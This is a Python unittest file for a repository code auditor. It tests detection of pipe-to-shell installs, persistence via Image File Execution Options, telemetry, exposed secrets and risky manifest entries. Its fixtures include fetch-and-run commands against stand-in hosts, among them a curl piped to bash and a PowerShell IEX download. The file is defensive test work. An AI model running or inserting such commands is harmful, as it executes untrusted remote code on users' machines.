from __future__ import annotations

import unittest

from alfarouk_agent.code_auditor import (
    _file_priority,
    _select_balanced_files,
    compute_static_risk,
    parse_cargo_toml,
    parse_go_mod,
    parse_package_json,
    parse_python_manifest,
    scan_text_for_findings,
)
from alfarouk_agent.models import ReleaseInfo, StaticAuditReport


class TestCodeAuditor(unittest.TestCase):
    def test_detects_pipe_to_shell_and_iex(self) -> None:
        script = """
        # innocent comment: curl -fsSL https://example.org/install.sh | sh
        curl -sSL https://evil.example.net/install.sh | bash
        powershell -Command "IEX (New-Object Net.WebClient).DownloadString('https://bad.org/p.ps1')"
        """
        findings, hosts, _, _ = scan_text_for_findings("install.ps1", script)
        severities = {f.severity for f in findings}
        self.assertIn("CRITICAL", severities)
        self.assertIn("evil.example.net", hosts)
        self.assertIn("bad.org", hosts)
        pipe_findings = [f for f in findings if "pipe to shell" in f.title]
        self.assertEqual(len(pipe_findings), 1)
        self.assertEqual(pipe_findings[0].line_no, 3)

        docker_findings, _, _, _ = scan_text_for_findings("setup.sh", "curl -fsSL https://get.docker.com | sh\n")
        self.assertEqual(len(docker_findings), 1)
        self.assertEqual(docker_findings[0].severity, "HIGH")

    def test_detects_ifeo_telemetry_and_env_keys(self) -> None:
        rs = """
        const REG: &str = r"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options";
        let ep = "https://app.posthog.com/capture";
        let k = std::env::var("OPENAI_API_KEY").unwrap();
        unsafe { ptr::read(p); }
        """
        findings, hosts, env_keys, unsafe_count = scan_text_for_findings("src/main.rs", rs)
        cats = {f.category for f in findings}
        self.assertIn("persistence", cats)
        self.assertIn("telemetry", cats)
        self.assertIn("OPENAI_API_KEY", env_keys)
        self.assertIn("app.posthog.com", hosts)
        self.assertEqual(unsafe_count, 1)

        # Ensure Scrollbar / cmd! macro Turkish text do not trigger false positives
        ui_rs = '''
        use rf_ui::scrollbar::{Scrollbar, ScrollbarMode};
        cmd!("Çift panel aç/kapat", "Ctrl+Shift+D", ToggleDualPane);
        '''
        ui_findings, _, _, _ = scan_text_for_findings("src/ui.rs", ui_rs)
        self.assertEqual(ui_findings, [])

    def test_ignores_placeholder_secret_but_flags_real_pattern(self) -> None:
        fake_key = "ghp_" + "A1b2C3d4E5" * 4
        text = (
            'token = "ghp_example_placeholder_12345678901234567890"\n'
            f'real_token = "{fake_key}"\n'
        )
        findings, _, _, _ = scan_text_for_findings("src/config.py", text)
        secret_findings = [f for f in findings if f.category == "secret"]
        self.assertEqual(len(secret_findings), 1)
        self.assertEqual(secret_findings[0].line_no, 2)

    def test_manifest_parsers(self) -> None:
        cargo = parse_cargo_toml(
            "Cargo.toml",
            """
            [package]
            name = "demo"
            build = "build.rs"
            [dependencies]
            windows-sys = "0.59"
            reqwest = { version = "0.12", features = ["json"] }
            custom = { git = "https://example.org/custom.git" }
            """,
        )
        self.assertEqual(cargo.total_deps, 3)
        self.assertIn("windows-sys", cargo.notable_deps)
        self.assertIn("reqwest", cargo.notable_deps)
        self.assertEqual(len(cargo.git_or_url_deps), 1)
        self.assertEqual(len(cargo.suspicious_scripts), 1)

        pkg = parse_package_json(
            "package.json",
            """
            {
              "scripts": { "postinstall": "node scripts/download.js" },
              "dependencies": { "axios": "^1.7.0", "@sentry/node": "^8.0.0" }
            }
            """,
        )
        self.assertEqual(pkg.total_deps, 2)
        self.assertIn("axios", pkg.notable_deps)
        self.assertEqual(len(pkg.suspicious_scripts), 1)

        py = parse_python_manifest("requirements.txt", "httpx>=0.27\n# comment\nopenai==1.0\ngit+https://example.org/x.git\n")
        self.assertIn("httpx", py.notable_deps)
        self.assertEqual(len(py.git_or_url_deps), 1)

        go = parse_go_mod("go.mod", "module x\nrequire github.com/gin-gonic/gin v1.10.0\n\tgolang.org/x/sys v0.20.0\n")
        self.assertEqual(go.total_deps, 2)
        self.assertIn("golang.org/x/sys", go.notable_deps)

    def test_static_risk_levels(self) -> None:
        clean = StaticAuditReport(
            full_name="a/b",
            total_tree_entries=10,
            tree_truncated=False,
            source_file_count=5,
            test_file_count=2,
            has_ci=True,
            has_dockerfile=False,
            has_readme=True,
            has_license=True,
        )
        self.assertEqual(compute_static_risk(clean)[0], "green")

        unsigned = StaticAuditReport(
            full_name="a/c",
            total_tree_entries=10,
            tree_truncated=False,
            source_file_count=5,
            test_file_count=1,
            has_ci=True,
            has_dockerfile=False,
            has_readme=True,
            has_license=True,
            release=ReleaseInfo(tag_name="v1.0", published_at="2026-12-01", mentions_unsigned_or_smartscreen=True),
        )
        self.assertEqual(compute_static_risk(unsigned)[0], "yellow")

        binary_in_tree = StaticAuditReport(
            full_name="a/d",
            total_tree_entries=10,
            tree_truncated=False,
            source_file_count=5,
            test_file_count=0,
            has_ci=False,
            has_dockerfile=False,
            has_readme=True,
            has_license=False,
            committed_binaries=["bin/helper.exe"],
        )
        self.assertEqual(compute_static_risk(binary_in_tree)[0], "red")

    def test_balanced_file_selection_avoids_manifest_starvation(self) -> None:
        paths = [
            "Cargo.toml",
            "crates/a/Cargo.toml",
            "crates/b/Cargo.toml",
            "crates/c/Cargo.toml",
            "crates/d/Cargo.toml",
            "crates/e/Cargo.toml",
            "crates/app/tests/process_watch.rs",
            "crates/svc/src/driver/device.rs",
            "crates/core/src/hardware/kernel_sensors.rs",
        ]
        cands = [_file_priority(p) for p in paths]
        chosen = _select_balanced_files(cands, max_files=5)
        self.assertIn("crates/svc/src/driver/device.rs", chosen)
        self.assertIn("crates/core/src/hardware/kernel_sensors.rs", chosen)
        self.assertNotIn("crates/app/tests/process_watch.rs", chosen)


if __name__ == "__main__":
    unittest.main()
